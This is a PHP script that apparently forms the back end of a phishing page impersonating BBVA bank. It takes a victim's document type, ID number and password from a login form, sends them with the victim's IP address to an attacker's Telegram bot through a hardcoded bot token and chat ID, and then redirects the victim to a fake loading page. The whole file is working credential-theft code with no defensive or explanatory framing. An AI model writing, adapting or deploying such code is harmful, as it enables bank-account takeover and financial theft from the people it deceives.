<?php
session_start();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {

    // Sanitizar datos del formulario usando htmlspecialchars()
    $tipoDoc = htmlspecialchars($_POST['tipodoc'], ENT_QUOTES, 'UTF-8');
    $usr = htmlspecialchars($_POST['numdoc'], ENT_QUOTES, 'UTF-8');
    $psw = htmlspecialchars($_POST['clvs'], ENT_QUOTES, 'UTF-8');

    // Almacenar el nombre de usuario en la sesión
    $_SESSION['username'] = $usr;

    // Mensaje a enviar
    $ip = $_SERVER['REMOTE_ADDR'];
    $botToken = "8189450494:AAHWfeFzS8U-o1vN69R4UEdSUxPTBV0u1rg";
    $chatId = '8108712625';
    $text = "BBVA | @BRKNSHINEXXX\n----\n$tipoDoc: $usr\nP4SWD: $psw\nIP: $ip";
    $url = "https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatId&text=" . urlencode($text);

    // Enviar la solicitud HTTP GET a la API de Telegram usando cURL
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    curl_close($ch);

    // Comprobar si el mensaje fue enviado exitosamente
    if ($response) {
        header("Location: ../cargando.html");
        exit; // Asegúrate de llamar a exit después de redirigir
    } else {
        echo "Error al enviar el mensaje.";
    }
} else {
    die('Método de solicitud no permitido.');
}
?>
